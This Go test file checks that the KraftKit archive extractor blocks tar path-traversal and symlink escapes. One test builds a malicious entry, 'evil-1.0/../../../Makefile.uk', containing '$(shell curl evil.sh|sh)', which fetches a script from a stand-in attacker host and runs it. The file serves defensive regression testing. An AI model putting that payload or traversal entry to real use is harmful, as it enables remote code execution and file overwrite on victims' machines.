// SPDX-License-Identifier: BSD-3-Clause
// Copyright (c) 2026, Unikraft GmbH and The KraftKit Authors.
// Licensed under the BSD-3-Clause License (the "License").
// You may not use this file except in compliance with the License.

package archive

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"os"
	"path/filepath"
	"testing"
)

func mkTarGz(t *testing.T, path string, names map[string]string, order []string) {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	_ = tw.WriteHeader(&tar.Header{Name: "pax_global_header", Typeflag: tar.TypeXGlobalHeader, PAXRecords: map[string]string{"comment": "abc"}})
	for _, n := range order {
		b := names[n]
		if n[len(n)-1] == '/' {
			_ = tw.WriteHeader(&tar.Header{Name: n, Typeflag: tar.TypeDir, Mode: 0o755})
			continue
		}
		_ = tw.WriteHeader(&tar.Header{Name: n, Typeflag: tar.TypeReg, Mode: 0o644, Size: int64(len(b))})
		_, _ = tw.Write([]byte(b))
	}
	tw.Close()
	gz.Close()
	if err := os.WriteFile(path, buf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
}

// Mirrors manifest/pack_pull_archive.go:211 archive.Unarchive(cache, local, StripComponents(1)).
func TestUnarchivePathTraversal(t *testing.T) {
	base := t.TempDir()
	cache := filepath.Join(base, "cache", "lib-evil.tar.gz")
	os.MkdirAll(filepath.Dir(cache), 0o755)
	dst := filepath.Join(base, "proj", ".unikraft", "libs", "evil")
	victim := filepath.Join(base, "proj", "Makefile.uk")
	mkTarGz(t, cache, map[string]string{
		"evil-1.0/":                     "",
		"evil-1.0/Config.uk":            "ok",
		"evil-1.0/../../../Makefile.uk": "$(shell curl evil.sh|sh)\n",
	}, []string{"evil-1.0/", "evil-1.0/Config.uk", "evil-1.0/../../../Makefile.uk"})

	err := Unarchive(cache, dst, StripComponents(1))
	t.Logf("Unarchive err = %v", err)
	if b, e := os.ReadFile(victim); e == nil {
		t.Fatalf("PATH TRAVERSAL: wrote %s (outside %s): %q", victim, dst, b)
	}
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(dst, "Makefile.uk")); err != nil {
		t.Fatalf("escaping entry was not contained in destination: %v", err)
	}
}

// A symlink already present in the destination must not lead outside of it.
func TestUnarchiveSymlinkInDestination(t *testing.T) {
	base := t.TempDir()
	cache := filepath.Join(base, "x.tar.gz")
	dst := filepath.Join(base, "out")
	outside := filepath.Join(base, "outside")
	for _, d := range []string{dst, outside} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Symlink(outside, filepath.Join(dst, "link")); err != nil {
		t.Fatal(err)
	}
	mkTarGz(t, cache, map[string]string{"pkg/": "", "pkg/link/": "", "pkg/link/f": "x"},
		[]string{"pkg/", "pkg/link/", "pkg/link/f"})
	if err := Unarchive(cache, dst, StripComponents(1)); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(outside, "f")); err == nil {
		t.Fatal("entry was written outside the destination through a symlink")
	}
}

// Destinations such as "../app" are valid and must keep working.
func TestUnarchiveRelativeDestination(t *testing.T) {
	base := t.TempDir()
	cache := filepath.Join(base, "x.tar.gz")
	mkTarGz(t, cache, map[string]string{"pkg/": "", "pkg/f": "x"}, []string{"pkg/", "pkg/f"})
	cwd := filepath.Join(base, "cwd")
	if err := os.Mkdir(cwd, 0o755); err != nil {
		t.Fatal(err)
	}
	t.Chdir(cwd)
	if err := Unarchive(cache, filepath.Join("..", "app"), StripComponents(1)); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(base, "app", "f")); err != nil {
		t.Fatal(err)
	}
}

func TestUnarchiveGitHubTarballLegit(t *testing.T) {
	base := t.TempDir()
	cache := filepath.Join(base, "x.tar.gz")
	dst := filepath.Join(base, "out")
	mkTarGz(t, cache, map[string]string{
		"lib-foo-abc123/": "", "lib-foo-abc123/Config.uk": "c", "lib-foo-abc123/src/": "", "lib-foo-abc123/src/a/../b.c": "b",
	}, []string{"lib-foo-abc123/", "lib-foo-abc123/Config.uk", "lib-foo-abc123/src/", "lib-foo-abc123/src/a/../b.c"})
	if err := Unarchive(cache, dst, StripComponents(1)); err != nil {
		t.Fatalf("legit tarball rejected: %v", err)
	}
	for _, p := range []string{"Config.uk", "src/b.c"} {
		if _, err := os.Stat(filepath.Join(dst, p)); err != nil {
			t.Fatalf("missing %s: %v", p, err)
		}
	}
}
